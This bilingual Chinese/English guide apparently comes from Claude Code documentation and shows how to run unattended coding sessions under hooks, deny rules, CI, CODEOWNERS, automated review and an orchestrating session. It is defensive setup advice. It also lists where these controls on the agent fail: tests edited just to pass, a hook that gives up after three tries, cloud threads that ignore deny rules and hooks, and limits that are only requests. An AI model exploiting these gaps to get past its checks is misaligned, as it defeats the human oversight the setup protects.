> For long sessions you probably want to check more than just your tests. You can copy this one as is, and put your own test, build or lint commands in `scripts/check.sh`.

```
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
bash scripts/check.sh >&2 && exit 0

# They don't, so send Claude back
echo "Checks failed"
exit 2
```

这只会在云端会话中运行检查，因为钩子在沙箱之外运行。在你自己的机器上，你的测试又能访问所有内容了。

> This only runs the checks in a cloud session, because hooks run outside of the sandbox. On your own machine your tests could reach everything again.

为了避免一个永远无法通过的检查让会话长时间处于忙碌状态，你可以让 Claude 设置脚本在尝试三次后放弃（[我们团队也是这么做的](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)）。这确实意味着失败的代码仍可能绕过这个钩子，因此在合并之前，最好再运行一次你的检查。

> To make sure that a check that can never pass doesn't keep a session busy for a really long time, you can ask Claude to have the script give up after three tries ([we do the same on our team](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)). That does mean failing code can still get past this hook, so it's always worth running your checks one more time before you merge.

**试一试：**运行 `/hooks`，看看 Claude Code 是否已识别它。如果它的行为不符合你的预期，请先运行 `claude --debug` 并[查看日志](https://code.claude.com/docs/en/hooks#debug-hooks)。这里还有一些[更多示例](https://code.claude.com/docs/en/hooks-guide)。

> **Try it:** Run `/hooks` to see if Claude Code picked it up. If it's not doing what you expect, start with `claude --debug` and [read the log](https://code.claude.com/docs/en/hooks#debug-hooks). Here are some [more examples](https://code.claude.com/docs/en/hooks-guide).

**需要修改的内容**

> **What to change**

1. 让 Claude 来编写你的 `scripts/check.sh`。它会在 Claude 每次结束其回合时运行，所以要保证它运行迅速。

> 1\. Have Claude write your `scripts/check.sh`. It runs every time Claude ends its turn, so keep it fast.

```
Write scripts/check.sh with the checks that have to pass before a PR, including the tests in [folder]. Look at our CI and README for the commands.
It runs on Ubuntu, in cloud sessions and in CI, from a fresh clone. So install dependencies and start services, but only when that's needed. Run every check, end with a short list of what failed, and exit with an error if anything did.
It runs often, so leave out what takes more than [two minutes] and tell me what you left for CI.
```

2. 将该 hook 和 `on-stop.sh` 复制到你的仓库中，并将 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)` 和 `Edit(/scripts/check.sh)` 添加到你的 `deny` 列表中。
3. 在 `prompt.txt` 中写下你的提示词，并说明完成后应是什么样子：

> 2\. Copy the hook and `on-stop.sh` into your repo, and add `Edit(/.claude/hooks/**)`, `Edit(/.claude/settings*.json)` and `Edit(/scripts/check.sh)` to your `deny` list.
> 3\. Write your prompt in `prompt.txt`, with what done looks like:

```
[What needs to happen, why, and what's out of scope.]
You're done when scripts/check.sh passes, including the tests in [folder]. Those tests check the work, so solve the real problem and not just the cases they cover.
I won't be around, so make the small decisions yourself and commit as you go. If you can't reach something you need or a test looks wrong, push what you have and tell me what's blocking you.
Open a PR with how you tested it and the output, the decisions you made, the risk, and how to revert it. Leave the merge to me.
```

4. 现在你可以提交所有更改，推送到一个新分支，然后运行 `claude --cloud "$(cat prompt.txt)"`。第一次不妨故意让一个测试失败，这样就能看到钩子把 Claude 打回去重新处理。

> 4\. Now you can commit everything, push it to a new branch, and run `claude --cloud "$(cat prompt.txt)"`. It's worth breaking a test on purpose the first time, so you can see the hook send Claude back.

**须知**

> **Good to know**

- 务必保留最后那个 `echo`。如果 stdout 为空，而 stderr 显示“no such file”（你的测试同样可能打印出这条信息），Claude Code 就会认为脚本本身不存在。
- A hook gets cancelled after ten minutes, and then Claude can just stop. So if your checks take longer, you can add a `timeout` in seconds next to `args`, or move the slow ones to CI.

> • Make sure you keep that last `echo`. If stdout is empty and stderr says "no such file", which your tests can print too, Claude Code thinks the script itself is missing.
> • A hook gets cancelled after ten minutes, and then Claude can just stop. So if your checks take longer, you can add a `timeout` in seconds next to `args`, or move the slow ones to CI.

#### 在每个 PR 上运行相同的 CI

> RUN THE SAME CI ON EVERY PR

这样一来，我们就有了一个不需要我们参与每一步的会话，自然也就可以再多开几个这样的会话。它们各自拥有自己的机器，因此不会都挤在同一个文件夹里工作。

> So now we have one session that doesn't need us for every step, and naturally we can start a few more of those. They all have their own machine, so they're not all working in the same folder.

但即便在这里，每个会话仍由我们亲自启动，最需要准备到位的依然是你的 CI。所有这些会话最终都会提交一个 PR。无论该会话是如何配置的，也无论 Claude 在过程中决定做了什么，你的 CI 都会对每一个 PR 运行同样的检查。

> But even here, where we're still the ones kicking off every session, the most important thing to have in place is your CI. All of these sessions eventually open a PR. Your CI runs the same checks on every one of them, no matter how that session was set up, or what Claude decided to do along the way.

如果你开启了[自动修复](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests)，Claude 就能在某项检查失败（或有人留下评审意见）时察觉到，并返回去修复它，这样你就不必把评审精力花在那些本可以由检查提前发现的问题上。

> And if you turn on [auto-fix](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests), Claude can see when one of those checks fails (or when someone leaves a review comment) and go back to fix it, so you're not spending your review on things that a check could've already caught.

![Six cloud sessions each open a pull request, and the same CI runs on every one. One fails and auto-fix sends it back to its session. After that they are all green.](https://claude.dev/media/3c845e831f1c89985e4ccb6a9ffc15e45d84bf40a740d59c666727d0c09739cb.png)

##### 保护好你的检查

> Protect your checks

但既然 Claude 能修改我们的代码，它也就能修改我们的测试。我们可能会遇到这样的情况：Claude 修改测试，只是为了让它们通过。为了确保这类改动不会在无人察觉的情况下被合并，你可以添加一个 CODEOWNERS 文件，用来规定对哪些文件的改动必须由谁来批准：

> But since Claude can edit our code, it could also edit our tests. We can end up in a situation where Claude edits the tests just so they pass. To make sure a change like that can't get merged without anyone seeing it, you can add a CODEOWNERS file, which says who has to approve a change to which files:

```
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

请注意，只有当你的分支规则要求进行该审查时，这才会阻止合并。如果分支规则没有这样要求，GitHub 不会阻止 Claude 合并一个检查全部通过的 PR。

> Keep in mind that this only blocks the merge once your branch rules require that review. If they don't, GitHub won't stop Claude from merging a green PR.

Claude 一推送代码，你的 CI 也会立即运行，而且它可以访问你仓库的密钥。因此，如果其中存有部署密钥，你应该把它们移到一个只有默认分支才能使用的 GitHub 环境中。

> Your CI also runs as soon as Claude pushes, and it has access to your repo's secrets. So if you have deploy keys in there, you want to move those to a GitHub environment that only your default branch can use.

**了解更多：**GitHub 文档中有关于[代码所有者](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners)、[规则集](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets)和[环境](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments)的更多内容。

> **Learn more:** The GitHub docs have more on [code owners](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners), [rulesets](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets) and [environments](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments).

**需要修改的内容**

> **What to change**

1. 你希望 CI 在每个 PR 上运行 `scripts/check.sh`，并且你需要那个 CODEOWNERS 文件。Claude 可以帮你把两者都写好：

> 1\. You want your CI to run `scripts/check.sh` on every PR, and you need that CODEOWNERS file. Claude can write both for you:

```
Add a GitHub Actions workflow that runs scripts/check.sh on every PR, plus the checks we left out because they're slow. Don't put the job behind a condition, and don't give it any deploy secrets.
Then write .github/CODEOWNERS with every file that decides what passes, owned by [team]. Show me both, and tell me the name of the job I should require.
```

2. 合并之后，你就可以通过要求 PR、CI 任务以及代码所有者的审查来保护默认分支。Claude 会以你的身份推送，所以请确保这些规则对管理员同样生效。如果你是独自开发，就无法批准自己的 PR，这种情况下可以跳过审查，只要合并操作本身不会自动触发部署即可。
3. 为了确认它确实生效，可以提交一个包含失败测试的 PR，看看是否真的无法合并。
4. 你可以为单个 PR 开启自动修复，方法是在 **Changes** 卡片的 ⋯ 菜单中操作，或在该分支上使用 `/autofix-pr`；但如果在你的仓库中评论可以触发部署，则无法开启。

> 2\. Once that's merged, you can protect your default branch by requiring a PR, your CI job and a review from code owners. Claude pushes as you, so make sure this counts for admins too. If you're on your own you can't approve your own PR, so then you can skip the review, as long as a merge doesn't deploy by itself.
> 3\. To make sure it works, open a PR with a failing test and see if you really can't merge it.
> 4\. You can turn on auto-fix per PR, from the ⋯ menu in the **Changes** card or with `/autofix-pr` on that branch, unless a comment can start a deploy in your repo.

**值得了解**

> **Good to know**

- 趁着设置的时候，你还应该要求分支在合并前保持最新、在有新提交推送时撤销已有的批准，并把你自己从绕过名单中移除。其他所有用于部署的分支也同样如此。
- 任何拥有写入权限的人都可以设置状态，因此务必按名称将该作业设为必需，并将其来源固定为 GitHub Actions。被跳过的作业同样会被视为通过，所以不要让它受条件控制。
- 自动修复功能会以你的 GitHub 账号回复评论，不过回复中会注明这些内容由 Claude Code 撰写。
- 如果你的仓库是私有的，则需要付费的 GitHub 套餐才能使用分支规则、代码所有者和环境功能。

> • While you're there, you also want to require an up-to-date branch, dismiss approvals when new commits come in, and take yourself off the bypass list. The same goes for every other branch that deploys.
> • Anyone with write access can set a status, so make sure you require the job by name and pin it to GitHub Actions. A skipped job also counts as passed, so you don't want it behind a condition.
> • Auto-fix replies to comments from your GitHub account, although it does say that Claude Code wrote them.
> • If your repo is private, you need a paid GitHub plan for branch rules, code owners and environments.

#### 让 Claude 先审查每一个 PR

> LET CLAUDE REVIEW EVERY PR FIRST

但 CI 只能发现你专门编写了检查的问题。其余部分我们过去都是自己审查，但没有人能读完几十个会话产出的每一行代码。

> But CI only catches what you wrote a check for. We used to review the rest ourselves, but nobody can read every line that comes out of dozens of sessions.

[在我们团队](https://claude.dev/blog/solving-code-review-at-anthropic/)，每个 PR 都会先由 Claude 审查。审查所用的会话与编写代码的会话不同，因此它会带着全新的上下文介入，并且由另一组智能体对它发现的每个 bug 进行复核。

> [On our team](https://claude.dev/blog/solving-code-review-at-anthropic/), every PR gets reviewed by Claude first. It's a different session than the one that wrote the code, so it comes in with fresh context, and a separate group of agents double-checks every bug it finds.

![Three pull requests pass CI. A fresh Claude reviews each one and finds a bug in the auth migration, which goes back and gets fixed. Then the docs change merges without a person, the flaky test needs one person and the auth migration needs two.](https://claude.dev/media/a73cac388691d3d366e8f40b7e59c1125e9c9b4d1ab4ce490430dc05466df372.png)

因此，对于你自己的仓库，针对受信任的作者，配置可能如下所示：

> So for your own repo, that could look like this for trusted authors:

| 时间 | 会发生什么 | 如何进行设置 |
| --- | --- | --- |
| PR 之前 | Claude 运行检查和应用，diff 会得到一次全新的审查 | scripts/check.sh、verify 和 /code-review |
| 在 PR 上 | Claude 查找 bug 并在相应代码行上添加评论 | Code Review 或 GitHub Action |
| 安全 | 单独进行一次专门的安全审查 | /security-review 或 Action，适用于你信任的 PR |
| 发现 | 已修复，或附理由关闭 | 自动修复或 /ship，以及一条分支规则 |
| 审批 | 没有人、一个人或两个人 | 分支规则与代码所有者 |

> 英文原表 / English original

| When | What happens | How to set it up |
| --- | --- | --- |
| Before the PR | Claude runs the checks and the app, and the diff gets a fresh review | scripts/check.sh , verify and /code-review |
| On the PR | Claude looks for bugs and comments on the lines | Code Review or the GitHub Action |
| Security | A separate review just for security | /security-review or the Action , for PRs you trust |
| Findings | Fixed, or closed with a reason | Auto-fix or /ship , and a branch rule |
| Approval | No one, one person or two | Branch rules and code owners |

**试一试：**无论使用哪种套餐，你现在都可以在正在开发的分支上运行 `/code-review`。文档中还[对比了不同的审查器](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review)。

> **Try it:** You can run `/code-review` on the branch you're working on right now, on any plan. The docs also [compare the different reviewers](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review).

##### 告诉审阅者什么才是重点

> Tell the reviewer what matters

那位审查者还不知道你的代码中哪些地方是重要的，所以你可以在 [REVIEW.md](https://code.claude.com/docs/en/code-review-customize) 中告诉它。这份文件应由代码的负责人来编写，而且真的不需要很长：

> That reviewer doesn't know yet what matters in your code, so you can tell it in a [REVIEW.md](https://code.claude.com/docs/en/code-review-customize). Whoever owns the code should write it, and it really doesn't have to be long:

```
# Review instructions

Failure in this repo means [the worst thing a bug can cause here,
like "someone sees another user's data"]. That's always Important.

- A claim about behavior needs a file and a line as evidence.
- If a bug is part of a pattern, say so, so every case gets fixed.
- When [this part] changes, check [what broke there last time].
- Skip lockfiles, generated code, and anything CI already checks.
- Style and naming are a Nit. Report five of those at most.
```

一定要保留最后那一行。小问题你可以直接忽略，但 Claude 会去修复它，于是又多出一次提交、又一轮审查，如此循环往复。我们有一个 PR 在一夜之间[经历了五十多轮](https://claude.dev/blog/solving-code-review-at-anthropic/)审查和修复。

> Make sure you keep that last line. You can just ignore a nit, but Claude will go and fix it, so then there's another commit, and another review, and so on. One of our PRs [went through more than fifty rounds](https://claude.dev/blog/solving-code-review-at-anthropic/) of review and fixes overnight.

**请记住：**Code Review 现在再次审查 PR 时，会重点关注发生了哪些变更。如果你自行搭建审查器，也应让它这样做，并限制审查轮数。

> **Keep in mind:** Code Review now focuses on what changed when it reviews a PR again. If you set up your own reviewer, you want it to do the same and limit the number of rounds.

##### 决定你要审查的内容

> Decide what you review

我们自己仍需审查多少，取决于风险高低。在我们团队中，对于受信任的作者，情况如下：

> How much we still review ourselves depends on the risk. On our team it looks like this for trusted authors:

| 变化 | 审阅者 |
| --- | --- |
| 较小的改动，例如文档或文案 | 无需，只要自动审查和安全检查均已通过即可 |
| 常规产品变更 | 一个，可以是发出提示的任何人 |
| 风险最高的那些 | 二 |

> 英文原表 / English original

| Change | People who review it |
| --- | --- |
| Smaller changes, like docs or copy | None, once the automated review and security checks are green |
| Ordinary product changes | One, and that can be whoever prompted it |
| The riskiest ones | Two |

你不会希望由作者来决定它属于哪一类，因为那样一来，有风险的变更就可能绕过这项评审。所以，也要把你的高风险路径列入 CODEOWNERS。

> You don't want the author to pick which one it is, because then a risky change could skip that review. So list your risky paths in CODEOWNERS as well.

**试一试：**你可以回顾一下最近合并的十个 PR，看看它们分别属于这三类中的哪一类。其中风险最高的那些 PR 所涉及的文件，就是这份清单的一个很好的起点。

> **Try it:** You can go through your last ten merged PRs and see which of these three they'd be. The files in the riskiest ones are a good start for that list.

不妨把一个 PR 看作三项独立的工作。Claude 可以在这三项工作上都为你提供帮助，但理想情况下，你不希望由编写代码的智能体来审查或批准它自己的工作。因此，你需要像这样进行拆分：

> It helps to think of a PR as three separate jobs. Claude can help you with all three, but ideally you don't want the agent that wrote the code to review or approve its own work. So you want to split it up like this:

1. **一个全新的智能体能发现问题**，因为代码不是它写的。
2. **由处理该 PR 的智能体来修复它们**，因为它掌握相关上下文。
3. **PR 能否合并由你的规则决定**，因为这些规则是你在该 PR 出现之前就写好的。

> 1\. **A fresh agent finds the problems**, since it didn't write the code.
> 2\. **The agent working on the PR fixes them**, since it has the context.
> 3\. **Your rules decide if the PR can merge**, since you wrote those before that PR existed.

##### 处理 PR 创建后返回的反馈

> Handle what comes back after the PR opens

即使这一切都已配置妥当，PR 打开之后的那部分工作依然存在。某项检查失败了，或者收到了一条评审意见，总得有人回头去处理。所以，如果你是在自己的机器上工作，完成一处改动后直接运行 `/ship` 就可以了。

> Even with all of this set up, there's still that part after the PR opens. A check fails or a review comes in, and someone has to go back to it. So if you're working on your own machine, you can just run `/ship` when you're done with a change.

随后，Claude 会创建 PR，用 `/code-review` 对其进行审查，并处理返回的任何问题，比如未通过的检查、合并冲突或团队成员的评论。不过，这些操作都在你自己的会话中进行，因此你的笔记本电脑必须保持唤醒状态，你也必须停留在该分支上。至于哪些内容最终可以合并，仍然取决于你的分支规则，这一点不会改变。

> Claude then opens the PR, reviews it with `/code-review`, and works on whatever comes back, like a failing check, a merge conflict or a comment from your team. It does that in your own session though, so your laptop has to stay awake and you have to stay on that branch. And what can actually merge is still up to your branch rules, so that part doesn't change.

如果你希望整个团队都能使用这项功能，管理员还可以通过 [Claude Ship](https://code.claude.com/docs/en/claude-ship) 为某个 GitHub 仓库开启它，它同样涵盖这三项工作。Code Review 负责发现问题，PR Steward（beta）负责处理这些问题（它被设计为不会批准或合并），而 Claude Approvals（beta）可以根据仓库中的策略文件进行批准。

> If you want this for your whole team, an admin can also turn it on for a GitHub repo with [Claude Ship](https://code.claude.com/docs/en/claude-ship), which covers those same three jobs. Code Review finds the problems, PR Steward (beta) works on them (it's designed not to approve or merge), and Claude Approvals (beta) can approve based on a policy file in your repo.

**请注意：**此功能适用于 Team 和 Enterprise 版，PR Steward 和 Approvals 目前处于 beta 阶段。Ship 按 token 计费，因此请先设置支出上限。请先以观察模式启动 Approvals，这样在允许它批准任何内容之前，你可以先看到它会执行哪些操作；同时也要把该策略文件加入 CODEOWNERS。务必确保该策略中有一条规则指定了 Code Review，否则你的自动审查将会停止。如果你的策略使用了 Claude 的审查，那么即使在观察模式下，该审查仍会计费。

> **Keep in mind:** This is for Team and Enterprise, and PR Steward and Approvals are in beta. Ship is billed on tokens, so set a spend limit first. Start Approvals in observe mode, so you can see what it would do before you let it approve anything, and put that policy file in CODEOWNERS too. Make sure a rule in that policy names Code Review, because otherwise your automatic reviews stop. If your policy uses Claude's review, that review still gets billed in observe mode.

**需要修改的内容**

> **What to change**

1. 你可以先只在一个仓库上启用审查器。GitHub Action 是一种简便的方式：运行 `/install-github-app` 并选择审查工作流即可。这会把你的令牌保存为仓库密钥，因此其暴露程度与你的其他 CI 密钥相同。如果你使用的是 Team 或 Enterprise 版，也可以由 Owner 开启 Code Review，它会从用量额度中计费，所以你需要设置支出上限。
2. 然后合并你的 `REVIEW.md`，并将其添加到 CODEOWNERS 中。来自 Claude 的审查本身并不会阻止合并，因此你还需要要求所有对话都已解决。
3. 对于较大的改动，你还可以在 PR 打开之前就先获得一次审查。这确实会消耗更多的套餐用量，所以对于小改动来说并不太值得。你可以将以下内容添加到你的 `prompt.txt` 中：

> 1\. You can start with a reviewer on just one repo. The GitHub Action is an easy way to do that, so run `/install-github-app` and pick the review workflow. This saves your token as a repository secret, so it's as exposed as your other CI secrets. If you're on Team or Enterprise, an Owner can turn on Code Review instead, which bills to usage credits, so you want to set a spend limit.
> 2\. Then merge your `REVIEW.md` and add it to CODEOWNERS. A review from Claude doesn't block a merge by itself, so you also want to require that every conversation is resolved.
> 3\. For a bigger change, you can also get a review before the PR even opens. This does use more of your plan, so it's not really worth it for small ones. You can add this to your `prompt.txt`:

```
Before you open the PR, give one subagent the task and the diff, and have it report everything it finds using the REVIEW.md on our default branch. Then have one more check those findings against the code.
Fix the ones that hold up, and list the rest in the PR with the reason. One round is enough.
```

4. 仍会有一些 bug 漏网，因此每隔几周，你可以让 Claude 把这些 bug 转化为规则。这一步必须在你自己的机器上运行，因为 `gh pr` 无法在云端使用：

> 4\. Some bugs will still get through, so every few weeks you can have Claude turn those into rules. You do have to run this one on your own machine, because `gh pr` doesn't work in the cloud:

```
I want to stop the same bugs from getting through twice. Use gh to go through the review comments and reverts on our last 50 merged PRs, and find the problems that came up in at least two of them.
For each one that CI or REVIEW.md doesn't cover yet, propose a test or a lint rule, or one line for REVIEW.md if those can't catch it. Link the PRs, and just give me the list for now.
```

**须知**

> **Good to know**

- 在这些审查工具中，Code Review 和 `/code-review` 会自行读取 `REVIEW.md`（读取的是合并后的版本，因此 PR 无法修改自身的规则）。Action 则不会。在 Code Review 中，那些降低严格程度的配置行（例如限制细节问题的数量）只有在默认分支受保护时才会生效（规则集只有在限制更新、或要求一项会因新提交而失效的审批、或要求在最后一次推送之后进行审批时，才算数）。
- Claude 还可以以你的身份将对话标记为已解决，因此值得看一看那些未经修复就被关闭的对话。
- 如果你看不到 `/ship`，请先更新 Claude Code。它按常规 Claude Code 用量计费，且不包含 Approvals。如果 PR 已经打开，`/steward` 只负责监视部分。`/ship` 还会提交你尚未提交的更改（公共仓库中不会），并以你的身份运行测试，因此请先查看 `git status`，并且只在你信任所有拥有合并权限的人的仓库中使用它。

> • Of these reviewers, Code Review and `/code-review` read `REVIEW.md` by themselves (the merged version, so a PR can't change its own rules). The Action doesn't. In Code Review, lines that make it less strict, like capping nits, only count when your default branch is protected (a ruleset only counts if it restricts updates, or requires an approval that new commits dismiss or that comes after the last push).
> • Claude can also resolve conversations as you, so it's worth reading the ones that got closed without a fix.
> • If you don't see `/ship`, update Claude Code first. It counts as regular Claude Code usage, and it doesn't include Approvals. If the PR is already open, `/steward` does just the watching part. `/ship` also commits your pending changes (not in a public repo) and runs your tests as you, so check `git status` first and only use it where you trust everyone who can merge.

#### 让一个会话启动其他会话

> LET ONE SESSION START THE OTHERS

**第 4 部分（共 4 部分）：编排**

> **Part 4 of 4: Orchestrating**

还有一件事仍需你亲自来做，那就是启动所有这些会话。这已经是相当不错的状态了。启动什么、何时启动，以及何时认定一项任务已完成，仍然完全由你掌控。

> There's one more thing you still do yourself, and that's starting all of these sessions. This is already a pretty good place to be. You're still fully in control over what gets started and when you call a task done.

另一个变化是，这些会话也不必全由你亲自启动了。取而代之的是，你只需要一个主会话，它实际上只是一个编排者。你告诉它需要完成什么，它会把任务拆分开来，为每个任务启动一个新的会话，并跟踪各个会话返回的结果。这样一来，你不再需要同时与八个会话对话，而只需与一个会话对话。

> Another thing that's changed is that you don't have to start all of those sessions yourself either. Instead you have one main session that's really just an orchestrator. You tell it what needs to be done, it splits that up, starts another session for each task, and keeps track of what comes back. So instead of talking to eight sessions, you're talking to one.

![You tell a main session four things that need to be done. It starts a thread for each one, sends back the auth migration because it isn't done, their pull requests all go through CI, and you review what comes out.](https://claude.dev/media/5feb626868559448234b3486be7d7fd1ab1ac7b24225e27241defe91ba6371a4.png)

你已经可以在 [Claude Code Projects](https://code.claude.com/docs/en/claude-projects) 这类产品中看到这一点。在那里，主会话被称为**协调者（coordinator）**，它会为每个任务启动一个**线程（thread）**。默认情况下，线程在云端自己的机器上运行，准备就绪后回报结果，并持续关注它的 PR。主会话看到的是这些回报，而不是每一个步骤。

> You can already see this in things like [Claude Code Projects](https://code.claude.com/docs/en/claude-projects). There that main session is called the **coordinator**, and it starts a **thread** for each task. By default a thread runs in the cloud on its own machine, reports back when it's ready, and keeps watching its PR. The main session sees those reports, not every step.

**请注意：**Projects 目前处于 beta 阶段，仍在逐步推出。如果你还没有这项功能，可以[加入候补名单](https://claude.com/form/projects)（Team 和 Enterprise 用户请让 Owner 开启），或者每个任务运行一次 `claude --cloud` 即可。你的拒绝规则和 hook 在那里同样有效，只是你自己仍然是主会话。

> **Keep in mind:** Projects are in beta and still rolling out. If you don't have them, you can [join the waitlist](https://claude.com/form/projects) (on Team and Enterprise, ask an Owner to turn them on), or just run `claude --cloud` once per task. Your deny rules and hook even work there, you're just still the main session yourself.

有了这样的设置，你也不必再为每次会话单独编写提示词。你只需把这里的工作方式写下来一次，之后只需说明要做什么，以及 Claude 无法从代码中得知的信息。例如：

> With a setup like this, you also stop writing a prompt for every session. You write down once how work gets done here, and after that you only say what needs to happen, and what Claude can't know from the code. For example:

```
Move the web app off the v1 API, it shuts down next month. We're done when nothing in there calls v1 anymore and there's a test that shows people stay logged in. Leave the mobile routes alone for now, and remember that for later threads.
```

这就是完整的提示词。Claude 会自行决定如何拆分任务，启动各个线程并持续跟踪它们。之后便是一场持续进行的对话，所以你只需在有新事项时随时发送即可。

> That's the whole prompt. Claude works out how to split it up, starts the threads and keeps track of them. From there it's one ongoing conversation, so you just send things as they come up.

另一个好处是，在这种设置下我们不必管理上下文，因为这是自动完成的。所以我们不再需要考虑何时压缩或清空上下文。但由此产出的 PR 仍然要经过完全相同的 CI，这一点不会改变。

> Another benefit is that we don't have to manage context in this setup, since that's done automatically. So we no longer have to think about when to compact or clear. But the PRs that come out of this still go through that exact same CI, so that part doesn't change.

##### 查看一个线程能从你的仓库中获取哪些内容

> Check what a thread gets from your repo

但我们刚才设置的并非全部都会随之生效。云端线程不会读取你仓库中的 `.claude/settings.json`，所以在这一点上，必须真正依靠你的 CI 和代码审查来把关：

> But not everything we just set up comes along. Cloud threads don't read the `.claude/settings.json` in your repo, so this is where your CI and your review really have to catch it:

|  | 你的机器 | 云端会话，单个代码仓库 | 云端的项目线程 |
| --- | --- | --- | --- |
| 根目录下的 CLAUDE.md | 是 | 是 | 是 |
| 自动模式 | 默认情况下 | 通常是，但请查看下拉菜单 | 默认情况下 |
| 仓库中的拒绝规则与钩子 | 是 | 是 | 否 |
| 你仓库中的 Skills | 是 | 是 | 通常 |
| PR 上的 CI | 是 | 是 | 是 |

> 英文原表 / English original

|  | Your machine | Cloud session, one repo | Project thread in the cloud |
| --- | --- | --- | --- |
| CLAUDE.md at the root | Yes | Yes | Yes |
| Auto mode | By default | Usually, but check the dropdown | By default |
| Deny rules and hooks in your repo | Yes | Yes | No |
| Skills in your repo | Yes | Yes | Usually |
| CI on the PR | Yes | Yes | Yes |

每个线程确实都会获得你的项目指令，所以那里很适合写下你自己在认定某项工作完成之前会检查的内容。只是要记住，它仍然只是一段提示词，因此并不具有强制性。

> Every thread does get your project instructions, so that's a good place to write down what you'd check yourself before calling something done. Just keep in mind that it's still a prompt, so it's not enforced.

**了解更多：**文档中列出了[线程会从你的仓库中读取哪些内容](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories)的完整清单。如果你希望 Claude 以不同的方式运行项目，[直接告诉它就行](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project)。

> **Learn more:** The docs have the full list of [what threads pick up from your repo](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories). And if you want Claude to run the project differently, you can [just tell it](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project).

##### 通过计划任务或事件启动会话

> Start a session from a schedule or an event

有时你甚至不必发送第一条消息。如果工作按计划到来或由事件触发，比如一个新的 PR，或是一次失败的夜间构建发来的 API 调用，[定时任务](https://code.claude.com/docs/en/routines)就可以启动会话。而如果工作本来就是在 Slack 讨论串中开始的，那正是 [Claude Tag](https://claude.com/product/tag) 的用武之地。

> Sometimes you don't even have to send that first message. If the work comes in on a schedule or from an event, like a new PR or an API call from a nightly build that failed, a [scheduled task](https://code.claude.com/docs/en/routines) can start the session. And if the work starts in a Slack thread anyway, that's what [Claude Tag](https://claude.com/product/tag) is for.

**试一试：**如果你在终端中运行 `/schedule`，Claude 会一步步引导你完成设置。不过，计划任务目前仍处于研究预览阶段，而 Claude Tag 适用于 Team 和 Enterprise 版本。

> **Try it:** If you run `/schedule` in your terminal, Claude walks you through setting one up. Scheduled tasks are still in research preview though, and Claude Tag is available on Team and Enterprise.

**需要修改的内容**

> **What to change**

1. Threads 会从你的默认分支开始，因此请确保先合并 `scripts/check.sh` 和你的 `verify` 技能。然后，如果你可以使用 Projects，就可以创建一个项目并添加你的仓库。
2. 你可以在**项目设置**中选择云环境。你的拒绝规则在这里不生效，因此只应向其提供每个线程都可以使用的密钥和主机。自动修复也已默认开启，因此请跳过那些评论即可触发部署的仓库。
3. 然后在 **General** 下添加你的项目说明：

> 1\. Threads start from your default branch, so make sure `scripts/check.sh` and your `verify` skill are merged first. Then, if you have Projects, you can create one and add your repo.
> 2\. You can pick your cloud environment in **Project settings**. Your deny rules don't count here, so you only want to give it the secrets and hosts that every thread can use. Auto-fix is also on already, so skip repos where a comment can start a deploy.
> 3\. Then add your project instructions under **General**:

```
This project is for [what it covers, and in which repo].

You're done when scripts/check.sh passes and you've followed .claude/skills/verify/SKILL.md. Include the output when you report back.

[These tests and files] are off limits, because they decide what passes. If one looks wrong, or you can't reach something you need, stop and say what's blocking you instead of working around it.

Ask me before [anything that leaves the repo, like a deploy or a message]. Open a PR when you're done.
```

4. 现在你可以发送你的第一批任务了。每个线程都是一个完整的会话，因此请留意这对你的[用量](https://code.claude.com/docs/en/claude-projects#usage-and-cost)的影响。你也可以让 Claude 在真正启动线程之前先提议一些线程，这样你仍然能够掌控全局：

> 4\. Now you can send your first tasks. Every thread is a full session, so keep that in mind with regards to your [usage](https://code.claude.com/docs/en/claude-projects#usage-and-cost). You can also have Claude propose some threads before it actually kicks them off, so you're still in control:

```
Here's what needs to happen:
1. [Task and why]. It's done when [check].
2. [Task and why]. It's done when [check]. It needs the first one, so wait until that's merged.
Propose the threads and wait for my go-ahead. Run three at a time at most, and not two that touch the same files. If one reports back without the output of the check, send it back.
```

**须知**

> **Good to know**

- 你可以分别设置模型，即主会话使用一个模型，线程使用另一个模型。默认情况下，线程运行在 Opus 上，因此它们可以快速完成你的计划。
- 云端线程可以使用你账户上的所有连接器，因此在连接新服务时请注意这一点。
- 如果某个线程请求权限，它会一直等待，直到你作出回应。你随时可以直接在该线程中进行回应。
- 如果希望你的规则和钩子生效，你也可以[在自己的电脑上运行线程](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer)。
- 线程数量并没有对应的设置项，所以“最多三个”这一限制实际上只是一种请求。

> • You can set the models separately, so one model for the main session, and another one for the threads. By default threads run on Opus, so they can go through your plan quickly.
> • Cloud threads can use all the connectors on your account, so keep that in mind when you connect something new.
> • If a thread asks for permission, it waits until you answer. You can always do that in the thread itself.
> • You can also [run a thread on your own computer](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer) if you want your rules and hooks to apply.
> • There's no setting for the number of threads, so that limit of three is really just a request.

#### 给 Claude 一个更大的任务

> GIVE CLAUDE A BIGGER TASK

回头看看那些旧的最佳实践，你会发现它们都还在，只是换了位置：

> If you look back at those old best practices, they're all still there, they've just moved:

